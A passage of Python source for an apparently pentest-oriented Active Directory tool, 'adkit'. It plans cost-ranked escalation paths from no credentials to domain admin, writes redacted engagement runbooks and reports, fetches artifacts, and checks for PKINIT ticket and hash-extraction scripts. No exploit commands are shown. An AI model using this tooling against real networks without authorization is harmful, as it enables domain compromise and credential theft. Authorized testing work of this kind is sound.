        cost, _serial, state, steps = heapq.heappop(queue)
        if state == goal:
            return steps, cost
        if cost > best.get(state, float("inf")):
            continue
        for target, options in graph.get(state, {}).items():
            for step in options:
                if step.get("risk") in avoid:
                    continue
                if target not in graph and target != goal:
                    continue
                new_cost = cost + RISK_COST.get(step.get("risk"), 1)
                if new_cost >= best.get(target, float("inf")):
                    continue
                best[target] = new_cost
                serial += 1
                heapq.heappush(queue, (new_cost, serial, target,
                                       steps + [{"from": state, "to": target, **step}]))
    return None


@closes_connections
def cmd_path(args):
    start = ladder_key(args.start)
    goal = ladder_key(args.to)
    known = set(NEXT_STEPS)
    if start not in known:
        raise SystemExit(unknown_state_message(args.start, known))
    if goal not in known:
        raise SystemExit(unknown_state_message(args.to, known))
    avoid = {risk.lower() for risk in split_targets(args.avoid)}
    unknown = avoid - set(RISK_COST)
    if unknown:
        raise SystemExit(f"unknown risk class(es): {', '.join(sorted(unknown))}")
    graph = ladder_graph(args.domain, args.dc, args.host, safe=args.safe)
    result = find_path(graph, start, goal, avoid)
    if result is None:
        raise SystemExit(f"no path {start} -> {goal}"
                         + (f" avoiding {', '.join(sorted(avoid))}" if avoid else ""))
    steps, cost = result
    if args.json:
        print(json.dumps({"schema_version": JSON_SCHEMA_VERSION,
                          "from": start, "to": goal, "cost": cost,
                          "avoid": sorted(avoid),
                          "steps": steps}, indent=2))
        return
    print(f"path: {start} -> {goal}  (cost {cost})")
    if avoid:
        print(f"avoiding: {', '.join(sorted(avoid))}")
    for number, step in enumerate(steps, 1):
        print(f"\n  {number}. {step['from']} -> {step['to']}  "
              f"[{step.get('risk', 'read')}]  {step['hint']}")
        if args.commands:
            for cmd in step["commands"]:
                print(f"       $ {cmd}")
        if step.get("recipes"):
            print("       recipes: " + ", ".join(step["recipes"][:3]))


def _ensure_runbook(path: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    if not path.exists():
        fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        with os.fdopen(fd, "w") as handle:
            handle.write(RUNBOOK_HEADER)
    else:
        # existing runbooks may predate private permissions
        try:
            os.chmod(path, 0o600)
        except OSError:
            pass


def _write_private(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    fd, tmp = tempfile.mkstemp(prefix=path.name + ".", dir=str(path.parent))
    try:
        try:
            os.fchmod(fd, 0o600)
        except (AttributeError, OSError):
            # Windows permissions are governed by the file's inherited ACL.
            pass
        with os.fdopen(fd, "w") as handle:
            handle.write(text)
        os.replace(tmp, path)
    except BaseException:
        try:
            os.unlink(tmp)
        except OSError:
            pass
        raise


def save_session(data: dict, directory: Path | None = None) -> Path:
    directory = directory or SESSION_DIR
    directory.mkdir(parents=True, exist_ok=True)
    try:
        os.chmod(directory, 0o700)
    except OSError:
        pass
    data = {**data, "updated": datetime.now(timezone.utc).isoformat(timespec="seconds")}
    path = directory / f"{data['id']}.json"
    _write_private(path, json.dumps(data, indent=2))
    return path


def load_session(which: str = "last", directory: Path | None = None) -> dict:
    directory = directory or SESSION_DIR
    if which != "last":
        candidate = Path(which).expanduser()
        path = candidate if candidate.is_file() else directory / f"{which}.json"
    else:
        files = sorted(directory.glob("*.json"), key=lambda p: p.stat().st_mtime)
        if not files:
            raise SystemExit(f"no saved sessions in {directory}")
        path = files[-1]
    if not path.exists():
        raise SystemExit(f"session not found: {which}")
    try:
        return json.loads(path.read_text())
    except (OSError, ValueError) as exc:
        raise SystemExit(f"cannot read session {path}: {exc}") from exc


def list_sessions(directory: Path | None = None) -> list:
    directory = directory or SESSION_DIR
    return sorted(directory.glob("*.json"), key=lambda p: p.stat().st_mtime)


def load_tags(path: Path | None = None) -> dict:
    """Local entry tags: {casefolded name: [tag, ...]}, no telemetry."""
    path = path or TAGS_FILE
    if not path.exists():
        return {}
    try:
        data = json.loads(path.read_text())
    except (OSError, ValueError):
        return {}
    entries = data.get("entries") if isinstance(data, dict) else None
    return entries if isinstance(entries, dict) else {}


def save_tags(entries: dict, path: Path | None = None) -> Path:
    path = path or TAGS_FILE
    path.parent.mkdir(parents=True, exist_ok=True)
    _write_private(path, json.dumps({"version": 1, "entries": entries},
                                    indent=2, sort_keys=True))
    return path


def update_tags(name: str, add: list, remove: list, path: Path | None = None) -> list:
    entries = load_tags(path)
    key = name.strip().casefold()
    current = [t for t in entries.get(key, []) if t not in remove]
    for tag in add:
        tag = tag.strip().lower()
        if tag and tag not in current:
            current.append(tag)
    if current:
        entries[key] = current
    else:
        entries.pop(key, None)
    save_tags(entries, path)
    return current


@closes_connections
def cmd_tag(args):
    if args.action == "list":
        entries = load_tags()
        if args.json:
            print(json.dumps({"schema_version": JSON_SCHEMA_VERSION,
                              "entries": entries}, indent=2, sort_keys=True))
            return
        if not entries:
            print("no tags yet: adkit tag add <entry> <tag>")
        for name in sorted(entries):
            print(f"{name}: {', '.join(sorted(entries[name]))}")
        return
    if not args.name:
        raise SystemExit(f"tag {args.action} needs an entry name")
    if not args.tags and args.action == "add":
        raise SystemExit("tag add needs at least one tag")
    tags = update_tags(args.name, args.tags if args.action == "add" else [],
                       args.tags if args.action == "remove" else [])
    if tags:
        print(f"{args.name}: {', '.join(sorted(tags))}")
    else:
        print(f"{args.name}: no tags")


def resolve_artifact_path(value: str, values: dict | None = None) -> str:
    """Make a captured ccache/pfx path absolute when it exists on this host."""
    path = Path(value).expanduser()
    if path.exists():
        return str(path.resolve())
    for base in ((values or {}).get("artifact_dir"), Path.cwd()):
        if base is None:
            continue
        candidate = Path(base) / value
        if candidate.exists():
            return str(candidate.resolve())
    return value


def choose_endpoint(endpoints: list, ports: tuple = (445, 88),
                    timeout: float = 1.5) -> str | None:
    """Pick the first reachable endpoint, falling back to the first listed."""
    if not endpoints:
        return None
    for endpoint in endpoints:
        for port in ports:
            if port_open(endpoint, port, timeout):
                return endpoint
    return endpoints[0]


def lock_backend() -> str:
    """Which advisory-lock backend this host can use; `none` means unlocked."""
    try:
        import fcntl  # noqa: F401
    except ImportError:
        try:
            import msvcrt  # noqa: F401
        except ImportError:
            return "none"
        return "msvcrt"
    return "fcntl"


def _lock_exclusive(fd: int) -> None:
    """Take an exclusive lock on `fd`, on POSIX or Windows."""
    try:
        import fcntl
    except ImportError:
        fcntl = None  # type: ignore[assignment]
    if fcntl is not None:
        try:
            fcntl.flock(fd, fcntl.LOCK_EX)
        except OSError:
            pass
        return
    try:
        import msvcrt
    except ImportError:
        return
    try:
        os.lseek(fd, 0, os.SEEK_SET)
        msvcrt.locking(fd, msvcrt.LK_LOCK, 1)
    except OSError:
        pass


def _append_private(path: Path, text: str) -> None:
    """Append under an exclusive lock; create the file 0600."""
    path.parent.mkdir(parents=True, exist_ok=True)
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_APPEND, 0o600)
    try:
        _lock_exclusive(fd)
        os.write(fd, text.encode())
    finally:
        os.close(fd)


def append_runbook(path: Path, have: str, service: str | None, steps: list,
                   target: str | None = None) -> None:
    """Write one ladder invocation as a report-style, checkbox-per-transition section."""
    path = path.expanduser()
    _ensure_runbook(path)
    lines = [f"\n## {datetime.now().strftime('%Y-%m-%d %H:%M')} \u2014 from `{have}`"
             + (f" (service: {service})" if service else "")
             + (f" (target: {target})" if target else ""), ""]
    for step in steps:
        lines.append(f"- [ ] **{step['target']}** \u2014 {step['hint']}")
        if step["recipes"]:
            lines.append("  - recipes: " + ", ".join(f"`{r}`" for r in step["recipes"]))
        for cmd in step["commands"]:
            lines.append("  ```")
            for chunk in redact_command(cmd).splitlines():
                lines.append("  " + chunk)
            lines.append("  ```")
        lines.append(f"  - next: `{step['more']}`")
    _append_private(path, "\n".join(lines) + "\n")
    print(f"runbook: appended to {path}", file=sys.stderr)


def append_pick(path: Path, entry_name: str, source: str, kind: str,
                command: str, secrets: dict | None = None,
                redact: bool = True) -> None:
    """Record a command yanked out of `pick` so the runbook reflects what was used."""
    path = path.expanduser()
    _ensure_runbook(path)
    head = f"\n## {datetime.now().strftime('%Y-%m-%d %H:%M')} \u2014 pick: `{entry_name}`"
    lines = [head, "", f"- [ ] **{kind}** \u2014 {source}", "  ```"]
    body = redact_command(command, secrets) if redact else (command or "")
    for chunk in body.rstrip().splitlines():
        lines.append("  " + chunk)
    lines.append("  ```")
    _append_private(path, "\n".join(lines) + "\n")
    print(f"runbook: appended pick to {path}", file=sys.stderr)


@closes_connections
def cmd_ad(args):
    if args.save and not args.next:
        raise SystemExit("--save only makes sense with --next")
    if args.next:
        if not args.have:
            raise SystemExit(
                "--next needs --have (no_creds, username, password, hash, tgt, tgs, shell, pfx)"
            )
        text, steps = print_ladder(args.have, args.service,
                                   domain=args.domain, dc=args.dc, host=args.host,
                                   safe=args.safe, quiet=args.json)
        if args.json:
            print(json.dumps({
                "schema_version": JSON_SCHEMA_VERSION,
                "have": ladder_key(args.have),
                "domain": args.domain, "dc": args.dc, "host": args.host,
                "steps": steps,
            }, indent=2))
            return
        if args.save:
            target = "  ".join(filter(None, [f"domain={args.domain}" if args.domain else "",
                                              f"dc={args.dc}" if args.dc else "",
                                              f"host={args.host}" if args.host else ""])) or None
            append_runbook(Path(args.runbook) if args.runbook
                           else RUNBOOK,
                           args.have, args.service, steps, target=target)
        return

    args.source = ["wadcoms"]
    conn = connect()
    rows = query_rows(conn, args)
    print(f"{len(rows)} AD technique(s)"
          + (f" for have={args.have}" if args.have else "") + "\n")
    for row in rows[: args.limit]:
        render_ad(row, techs_for(conn, row["id"]))
    if len(rows) > args.limit:
        print(f"\u2026 {len(rows) - args.limit} more — raise --limit")
    if args.have:
        print(f"next: adkit.py ad --have {args.have} --next")


JSON_SCHEMA_VERSION = 1
CONFIG_KEYS = ("domain", "dc", "host", "user", "service", "runbook")


def config_path(explicit: str | None = None) -> Path:
    if explicit:
        return Path(explicit).expanduser()
    override = os.environ.get("ADKIT_CONFIG")
    if override:
        return Path(override).expanduser()
    base = os.environ.get("XDG_CONFIG_HOME") or os.path.join(Path.home(), ".config")
    return Path(base) / "adkit" / "config.yml"


def load_config(explicit: str | None = None) -> dict:
    path = config_path(explicit)
    if not path.exists():
        return {}
    try:
        data = yaml.safe_load(path.read_text()) or {}
    except (OSError, yaml.YAMLError) as exc:
        raise SystemExit(f"cannot read config {path}: {exc}") from exc
    return data if isinstance(data, dict) else {}


def write_config(data: dict, explicit: str | None = None) -> Path:
    path = config_path(explicit)
    path.parent.mkdir(parents=True, exist_ok=True)
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w") as handle:
        yaml.safe_dump(data, handle, sort_keys=True)
    try:
        os.chmod(path, 0o600)
    except OSError:
        pass
    return path


def config_values(cfg: dict, profile: str | None) -> dict:
    merged = {}
    default = cfg.get("default")
    if isinstance(default, dict):
        merged.update(default)
    for key in CONFIG_KEYS:
        if key in cfg:
            merged.setdefault(key, cfg[key])
    profiles = cfg.get("profiles")
    if profile and isinstance(profiles, dict) and isinstance(profiles.get(profile), dict):
        merged.update(profiles[profile])
    return merged


def apply_config(args) -> None:
    """CLI flag > environment > profile > default, for commands that accept them."""
    cfg = load_config(getattr(args, "config", None))
    profile = getattr(args, "profile", None) or os.environ.get("ADKIT_PROFILE") \
        or cfg.get("profile")
    values = config_values(cfg, profile)
    for key in CONFIG_KEYS:
        if not hasattr(args, key) or getattr(args, key):
            continue
        env = os.environ.get("ADKIT_" + key.upper())
        if env:
            setattr(args, key, env)
        elif values.get(key):
            setattr(args, key, values[key])


@closes_connections
def cmd_config(args):
    data = load_config(args.config)
    if args.action == "path":
        print(config_path(args.config))
        return
    if args.action == "list":
        print(yaml.safe_dump(data, sort_keys=True), end="")
        return
    if args.action == "get":
        value = data
        for part in (args.key or "").split("."):
            if not isinstance(value, dict) or part not in value:
                raise SystemExit(f"config key not set: {args.key}")
            value = value[part]
        if isinstance(value, (dict, list)):
            print(yaml.safe_dump(value, sort_keys=True), end="")
        else:
            print(value)
        return

    parts = (args.key or "").split(".")
    if not args.key:
        raise SystemExit("config set/unset needs a key")
    if args.action == "set" and args.value is None:
        raise SystemExit("config set needs a value")
    if args.action == "set":
        cursor = data
        for part in parts[:-1]:
            cursor = cursor.setdefault(part, {})
            if not isinstance(cursor, dict):
                raise SystemExit(f"config key is not a table: {args.key}")
        cursor[parts[-1]] = args.value
    elif args.action == "unset":
        cursor = data
        for part in parts[:-1]:
            cursor = cursor.get(part)
            if not isinstance(cursor, dict):
                raise SystemExit(f"config key not set: {args.key}")
        cursor.pop(parts[-1], None)
    path = write_config(data, args.config)
    print(f"wrote {path}")

COMMANDS = ("build", "search", "pick", "show", "ad", "path", "doctor",
            "validate", "session", "web", "widget", "facets", "stats",
            "tag", "export", "import", "report", "completion", "config")
LADDER_STATES = ("no_creds", "username", "password", "hash", "tgt", "tgs",
                 "shell", "pfx", "service_account", "adcs", "acl",
                 "delegation", "local_admin", "trust", "domain_admin")
SOURCES = tuple(sorted(REPOS))

BASH_COMPLETION = r'''# bash completion for adkit
_adkit() {
  local cur prev
  COMPREPLY=()
  cur="${COMP_WORDS[COMP_CWORD]}"
  prev="${COMP_WORDS[COMP_CWORD-1]}"
  local cmds="__COMMANDS__"
  local states="__STATES__"
  local sources="__SOURCES__"
  case "$prev" in
    --have) COMPREPLY=( $(compgen -W "$states" -- "$cur") ); return ;;
    -s|--source) COMPREPLY=( $(compgen -W "$sources" -- "$cur") ); return ;;
    --runbook|--out) COMPREPLY=( $(compgen -f -- "$cur") ); return ;;
  esac
  if [[ $COMP_CWORD -eq 1 ]]; then
    COMPREPLY=( $(compgen -W "$cmds" -- "$cur") )
  fi
}
complete -F _adkit adkit adkit.py
'''

ZSH_COMPLETION = r'''#compdef adkit
_adkit() {
  local -a cmds states sources
  cmds=(__COMMANDS__)
  states=(__STATES__)
  sources=(__SOURCES__)
  _arguments -s \
    '1:command:($cmds)' \
    '--have[what you hold]:state:($states)' \
    '(-s --source)'{-s,--source}'[limit to one project]:source:($sources)' \
    '*:argument:_files'
}
compdef _adkit adkit
'''

FISH_COMPLETION = r'''# fish completion for adkit
complete -c adkit -f
complete -c adkit -n "__fish_use_subcommand" -a "__COMMANDS__"
complete -c adkit -l have -x -a "__STATES__"
complete -c adkit -s s -l source -x -a "__SOURCES__"
'''


def completion_script(shell: str) -> str:
    data = {"__COMMANDS__": " ".join(COMMANDS),
            "__STATES__": " ".join(LADDER_STATES),
            "__SOURCES__": " ".join(SOURCES)}
    template = {"bash": BASH_COMPLETION, "zsh": ZSH_COMPLETION,
                "fish": FISH_COMPLETION}[shell]
    for key, value in data.items():
        template = template.replace(key, value)
    return template


def cmd_completion(args):
    print(completion_script(args.shell), end="")


def load_runbook_text(path: str | None) -> str:
    path = Path(path).expanduser() if path else RUNBOOK
    if not path.exists():
        return ""
    return path.read_text(errors="replace")


def parse_runbook_sections(text: str) -> list:
    sections = []
    current = None
    for line in (text or "").splitlines():
        if line.startswith("## "):
            current = {"title": line[3:].strip(), "lines": []}
            sections.append(current)
        elif current is not None:
            current["lines"].append(line)
    return sections


def build_report(runbook: str | None = None, session: str | None = None,
                 title: str = "adkit engagement report") -> dict:
    raw = load_runbook_text(runbook)
    redacted = "\n".join(redact_command(line) for line in raw.splitlines())
    data = {"schema_version": JSON_SCHEMA_VERSION, "title": title,
            "generated": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M UTC"),
            "runbook": str(Path(runbook).expanduser() if runbook else RUNBOOK),
            "content": redacted,
            "sections": parse_runbook_sections(redacted)}
    if session:
        checkpoint = load_session(session)
        checkpoint = dict(checkpoint)
        checkpoint["values"] = {
            key: (REDACTED if key in ("password", "hash") and value else value)
            for key, value in (checkpoint.get("values") or {}).items()
        }
        checkpoint["artifacts"] = {
            key: (REDACTED if key == "hash" and value else value)
            for key, value in (checkpoint.get("artifacts") or {}).items()
        }
        data["session"] = checkpoint
    return data


@closes_connections
def cmd_report(args):
    report = build_report(args.runbook, args.session, args.title)
    if args.format == "json":
        body = json.dumps(report, indent=2)
    elif args.format == "html":
        body = ("<!doctype html><meta charset=\"utf-8\">\n"
                f"<title>{html.escape(report['title'])}</title>\n"
                "<style>body{font:14px/1.5 system-ui,sans-serif;max-width:1000px;"
                "margin:32px auto;padding:0 16px}pre{background:#f4f4f4;padding:16px;"
                "overflow:auto;white-space:pre-wrap}</style>\n"
                f"<h1>{html.escape(report['title'])}</h1>\n"
                f"<p class=\"meta\">Generated {html.escape(report['generated'])}</p>\n"
                f"<pre>{html.escape(report['content'])}</pre>\n")
    else:
        body = (f"# {report['title']}\n\n"
                f"Generated {report['generated']}\n\n"
                f"{report['content']}\n")
    if args.out:
        path = Path(args.out).expanduser()
        _write_private(path, body)
        print(f"wrote {args.format} report to {path}")
    else:
        print(body, end="" if body.endswith("\n") else "\n")


WIDGET_ZSH = """adkit-yank() {
  local cmd
  cmd=$({{PY}} {{SCRIPT}} pick) || return 1
  LBUFFER+=$cmd
  zle reset-prompt
}
zle -N adkit-yank
bindkey '^G' adkit-yank
"""

WIDGET_BASH = """_adkit_yank() {
  local cmd
  cmd=$({{PY}} {{SCRIPT}} pick) || return
  READLINE_LINE="${READLINE_LINE:0:$READLINE_POINT}$cmd${READLINE_LINE:$READLINE_POINT}"
  READLINE_POINT=$((READLINE_POINT + ${#cmd}))
}
bind -x '"\\C-g":_adkit_yank'
"""

WIDGET_POWERSHELL = r'''function global:adkit-yank {
  $cmd = & '{{PY}}' '{{SCRIPT}}' pick
  if ($LASTEXITCODE -eq 0 -and $cmd) {
    [Microsoft.PowerShell.PSConsoleReadLine]::Insert($cmd)
  }
}
Set-PSReadLineKeyHandler -Chord 'Ctrl+g' -ScriptBlock { adkit-yank }
'''


def pkinit_status() -> list[str]:
    """Where the PKINIT scripts the pfx ladder steps call actually live."""
    out = []
    for name in ("gettgtpkinit.py", "getnthash.py"):
        parts = resolve_command(f"python3 {name}").split()
        path = parts[1] if len(parts) > 1 and Path(parts[1]).is_file() else ""
        out.append(f"{name} {path or 'MISSING'}")
    return out


def selfcheck_rows(args) -> list[dict]:
    """What this install can actually do here, one verified line per capability."""
    rows: list[dict] = []

    def add(name: str, status: str, detail: str) -> None:
        rows.append({"name": name, "status": status, "detail": detail})

    py_ok = sys.version_info >= (3, 10)
    add("python", "PASS" if py_ok else "FAIL", platform.python_version())
    probe = sqlite3.connect(":memory:")
    try:
        probe.execute("CREATE VIRTUAL TABLE t USING fts5(x)")
        add("sqlite-fts5", "PASS", sqlite3.sqlite_version)
    except sqlite3.Error as exc:
        add("sqlite-fts5", "FAIL", f"FTS5 unavailable: {exc}")
    finally:
        probe.close()
    try:
        import yaml
        add("yaml", "PASS", getattr(yaml, "__version__", "present"))
    except ImportError:
        add("yaml", "WARN",
            "missing; read-only commands still work, build and plugins do not")
    if DB.exists():
        try:
            conn = sqlite3.connect(DB)
            try:
                count = conn.execute("SELECT COUNT(*) FROM entries").fetchone()[0]
            finally:
                conn.close()
            add("index", "PASS", f"{count} entries at {DB}")
        except sqlite3.Error as exc:
            add("index", "FAIL", f"{DB}: {exc}")
    else:
        add("index", "WARN", f"missing at {DB}; run: adkit build")
    try:
        cfg = load_config(getattr(args, "config", None))
        add("config", "PASS",
            f"{config_path(getattr(args, 'config', None))} ({len(cfg)} key(s))")
    except SystemExit as exc:
        add("config", "FAIL", str(exc))
    home = data_home()
    if home.exists():
        add("data-home", "PASS" if os.access(home, os.W_OK) else "FAIL", str(home))
    else:
        add("data-home", "WARN", f"{home} (created on first build)")
    if os.name == "nt":
        add("permissions", "WARN", "0600/0700 are not enforced on Windows; ACLs apply")
    else:
        add("permissions", "PASS", "private files use 0600/0700")
    backend = lock_backend()
    add("lock", "PASS" if backend != "none" else "WARN",
        backend if backend != "none"
        else "no advisory lock; concurrent appends can interleave")
    finder = fzf_binary()
    add("fzf", "PASS" if finder else "WARN",
        finder or "not found; pick and Ctrl-G are disabled")
    clip = clipboard_command()
    add("clipboard", "PASS" if clip else "WARN",
        " ".join(clip) if clip else "no clipboard helper; yank is disabled")
    shell = (os.environ.get("COMSPEC", "cmd.exe") if os.name == "nt"
             else os.environ.get("SHELL", "/bin/sh"))
    add("shell", "PASS", shell)
    add("platform", "PASS", f"{sys.platform} ({platform.machine()})")
    return rows


def cmd_selfcheck(args):
    """Prove a clean install here: hard requirements fail, helpers only warn."""
    rows = selfcheck_rows(args)
    failures = sum(1 for row in rows if row["status"] == "FAIL")
    warnings = sum(1 for row in rows if row["status"] == "WARN")
    if args.json:
        print(json.dumps({"schema_version": JSON_SCHEMA_VERSION,
                          "version": __version__, "ok": failures == 0,
                          "failures": failures, "warnings": warnings,
                          "checks": rows}, indent=2))
    else:
        print(f"adkit {__version__} selfcheck \u2014 {sys.platform} "
              f"({platform.machine()}), Python {platform.python_version()}\n")
        for row in rows:
            print(f"{row['status']:<5} {row['name']:<12} {row['detail']}")
        print(f"\n{failures} failed, {warnings} warning(s)")
    if failures:
        raise SystemExit(1)


# --------------------------------------------------------------------------- remote intake


class FetchError(Exception):
    """A remote fetch failed in a way the operator should see without a traceback."""


CLOUD_SCHEMES = ("s3", "gs", "az")


def redact_uri(uri: str) -> str:
    """Drop credentials and query strings, which is where signed URLs keep secrets."""
    parsed = urlparse(uri)
    if not parsed.scheme or not parsed.netloc:
        return uri
    netloc = parsed.netloc.rsplit("@", 1)[-1]
    path = parsed.path or ""
    if parsed.query:
        path += "?<redacted>"
    return f"{parsed.scheme}://{netloc}{path}"


def cloud_url(uri: str) -> str:
    """Map s3://, gs:// and az:// object URIs to their HTTPS endpoint."""
    parsed = urlparse(uri)
    scheme = parsed.scheme.lower()
    rest = parsed.path.lstrip("/")
    if scheme == "s3":
        url = f"https://{parsed.netloc}.s3.amazonaws.com/{rest}"
    elif scheme == "gs":
        url = f"https://storage.googleapis.com/{parsed.netloc}/{rest}"
    elif scheme == "az":
        container, _, blob = rest.partition("/")
        if not container or not blob:
            raise FetchError("az:// wants az://account/container/blob")
        url = f"https://{parsed.netloc}.blob.core.windows.net/{container}/{blob}"
    else:
        raise FetchError(f"unsupported cloud scheme: {scheme}")
    if parsed.query:
        url += "?" + parsed.query
    return url


def parse_ssh_target(target: str) -> tuple[str, str]:
    """Split `user@host:/path` without ever letting the path reach a shell unquoted."""
    host, separator, path = target.rpartition(":")
    if not separator or not host or not path:
        raise FetchError("ssh target must look like user@host:/path")
    return host, path


def build_headers(raw, token_env: str | None) -> dict:
    headers = {}
    for item in raw or []:
        name, separator, value = item.partition(":")
        name, value = name.strip(), value.strip()
        if not separator or not name or not value:
            raise SystemExit(f"--header wants 'Name: value', got {item!r}")
        if "\r" in name + value or "\n" in name + value:
            raise SystemExit("--header must not contain CR or LF")
        headers[name] = value
    if token_env:
        token = os.environ.get(token_env)
        if not token:
            raise SystemExit(f"--token-env {token_env} is not set")
        headers["Authorization"] = f"Bearer {token}"
    return headers


def fetch_http(url: str, headers: dict, timeout: float, max_bytes: int,
               insecure: bool, allow_http: bool):
    # fetch_one() already restricts the scheme; keep the guard next to urlopen so
    # file:/ and friends can never be reached even if this is called directly.
    if urlparse(url).scheme.lower() not in ("http", "https"):
        raise FetchError("only http and https URLs are fetched")
    request = urllib.request.Request(url, headers=headers, method="GET")
    context = ssl.create_default_context()
    if insecure:
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        print("[fetch] warning: TLS verification disabled by --insecure", file=sys.stderr)
    # Never follow redirects automatically: an otherwise trusted artifact URL
    # must not silently turn into a request to loopback, link-local or metadata
    # services. The operator can inspect and provide the final URL explicitly.
    class NoRedirectHandler(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, req, fp, code, msg, headers, new_url):
            return None

    opener = urllib.request.build_opener(
        NoRedirectHandler,
        urllib.request.HTTPSHandler(context=context),
    )
    with opener.open(request, timeout=timeout) as response:
        final_scheme = urlparse(response.geturl()).scheme.lower()
        if final_scheme == "http" and not allow_http:
            raise FetchError("redirected to plain http; refusing without --allow-http")
        declared = response.headers.get("Content-Length")
        if declared and declared.isdigit() and int(declared) > max_bytes:
            raise FetchError(f"object is larger than --max-bytes ({max_bytes})")
        chunks, total = [], 0
        while True:
            chunk = response.read(65536)
            if not chunk:
                break
            total += len(chunk)
            if total > max_bytes:
                raise FetchError(f"object is larger than --max-bytes ({max_bytes})")
            chunks.append(chunk)
        return (b"".join(chunks), response.headers.get("Content-Type", ""),
                response.status)


def fetch_ssh(target: str, timeout: float, max_bytes: int, trust_host: bool):
    """Read one file over OpenSSH in batch mode, with host keys checked by default."""
    host, path = parse_ssh_target(target)
    ssh = shutil.which("ssh")
    if not ssh:
        raise FetchError("ssh is not on PATH")
    policy = "accept-new" if trust_host else "yes"
    command = [ssh, "-o", "BatchMode=yes",
               "-o", f"ConnectTimeout={max(1, int(timeout))}",
               "-o", f"StrictHostKeyChecking={policy}",
               "--", host, "cat", "--", shlex.quote(path)]
    try:
        proc = subprocess.run(command, capture_output=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        raise FetchError(f"ssh timed out after {timeout:g}s") from None
    if proc.returncode != 0:
        lines = proc.stderr.decode(errors="replace").strip().splitlines()
        raise FetchError(f"ssh failed ({proc.returncode}): "
                         f"{lines[-1] if lines else 'no output'}")
    if len(proc.stdout) > max_bytes:
        raise FetchError(f"object is larger than --max-bytes ({max_bytes})")
    return proc.stdout, "application/octet-stream", 0


def fetch_one(target: str, args, headers: dict):
    """Dispatch one target; returns (bytes, content type, status, transport)."""
    scheme = urlparse(target).scheme.lower()
    if scheme in CLOUD_SCHEMES:
        target = cloud_url(target)
        scheme = "https"
    if scheme in ("http", "https"):
        if scheme == "http" and not args.allow_http:
            raise FetchError("refusing plain http; pass --allow-http for an isolated lab")
        data, content_type, code = fetch_http(
            target, headers, args.timeout, args.max_bytes, args.insecure,
            args.allow_http)
        return data, content_type, code, scheme
    if args.transport == "ssh" or (args.transport == "auto" and "://" not in target):
        data, content_type, code = fetch_ssh(
            target, args.timeout, args.max_bytes, args.trust_host)
        return data, content_type, code, "ssh"
    raise FetchError(f"unsupported target: {redact_uri(target)}")


def read_intake() -> list:
    if not INTAKE_MANIFEST.exists():
        return []
    entries = []
    for line in INTAKE_MANIFEST.read_text(errors="replace").splitlines():
        try:
            entries.append(json.loads(line))
        except ValueError:
            continue
    return entries


def store_intake(data: bytes, uri: str, transport: str, content_type: str,
                 code: int) -> dict:
    """Keep the bytes content-addressed and append one provenance line."""
    digest = hashlib.sha256(data).hexdigest()
    INTAKE_DIR.mkdir(parents=True, exist_ok=True)
    stored = INTAKE_DIR / digest
    if not stored.exists():
        fd = os.open(stored, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        with os.fdopen(fd, "wb") as handle:
            handle.write(data)
    entry = {"ts": datetime.now(timezone.utc).isoformat(timespec="seconds"),
             "transport": transport, "uri": redact_uri(uri),
             "sha256": digest, "bytes": len(data),
             "content_type": content_type, "code": code,
             "path": str(stored)}
    _append_private(INTAKE_MANIFEST, json.dumps(entry, sort_keys=True) + "\n")
    return entry


def cmd_fetch(args):
    """Pull an artifact from an HTTPS, cloud-object or SSH source and record it."""
    if args.list:
        entries = read_intake()
        if args.json:
            print(json.dumps({"schema_version": JSON_SCHEMA_VERSION,
                              "entries": entries}, indent=2))
        elif not entries:
            print("no fetched objects yet")
        else:
            for entry in entries:
                print(f"{entry.get('sha256', '')[:12]}  {entry.get('bytes', 0):>9}"
                      f"  {entry.get('transport', ''):<5}  {entry.get('uri', '')}")
        return
    if not args.target:
        raise SystemExit("fetch needs a target (or --list)")

    headers = build_headers(args.header, args.token_env)
    targets = [args.target, *(args.mirror or [])]
    errors = []
    for attempt in range(args.retries + 1):
        for target in targets:
            try:
                data, content_type, code, transport = fetch_one(target, args, headers)
            except FetchError as exc:
                errors.append(f"{redact_uri(target)}: {exc}")
                continue
            except (OSError, ValueError) as exc:
                errors.append(f"{redact_uri(target)}: {exc}")
                continue
            digest = hashlib.sha256(data).hexdigest()
            if args.sha256 and args.sha256.lower() != digest:
                print(f"fetch: sha256 mismatch: expected {args.sha256}, got {digest}",
                      file=sys.stderr)
                raise SystemExit(1)
            entry = store_intake(data, target, transport, content_type, code)
            if args.output:
                output = Path(args.output).expanduser()
                output.parent.mkdir(parents=True, exist_ok=True)
                fd = os.open(output, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
                with os.fdopen(fd, "wb") as handle:
                    handle.write(data)
            if args.json:
                print(json.dumps({"schema_version": JSON_SCHEMA_VERSION,
                                  "entry": entry}, indent=2))
            else:
                print(f"fetched {len(data)} bytes over {transport} from "
                      f"{redact_uri(target)}")
                print(f"sha256  {digest}")
                print(f"stored  {entry['path']}")
                if args.output:
                    print(f"copied  {args.output}")
            return
        if attempt < args.retries:
            time.sleep(min(2 ** attempt, 8))
    for error in errors:
        print(f"fetch: {error}", file=sys.stderr)
    raise SystemExit(1)


@closes_connections
def cmd_doctor(args):
    emit = (lambda *_a, **_k: None) if args.json else print
    payload = {"schema_version": JSON_SCHEMA_VERSION,
               "python": sys.version.split()[0], "pyyaml": yaml.__version__,
               "fzf": fzf_binary() or "MISSING",
               "clipboard": " ".join(clipboard_command() or []) or "MISSING",
               "index": str(DB) if DB.exists() else "MISSING \u2014 run build",
               "pkinit": pkinit_status(), "tools": [], "reachability": []}
    emit(f"python      {payload['python']}")
    emit(f"pyyaml      {payload['pyyaml']}")
    emit(f"fzf         {payload['fzf']}")
    emit(f"clipboard   {payload['clipboard']}")
    emit(f"index       {payload['index']}")
    for line in payload["pkinit"]:
        emit(f"pkinit      {line}")

    tools = set()
    if DB.exists():
        conn = connect()
        names = {n for chain in NEXT_STEPS.values()
                 for _, _, recipes, _ in chain for n in recipes}
        for name in names:
            row = conn.execute(
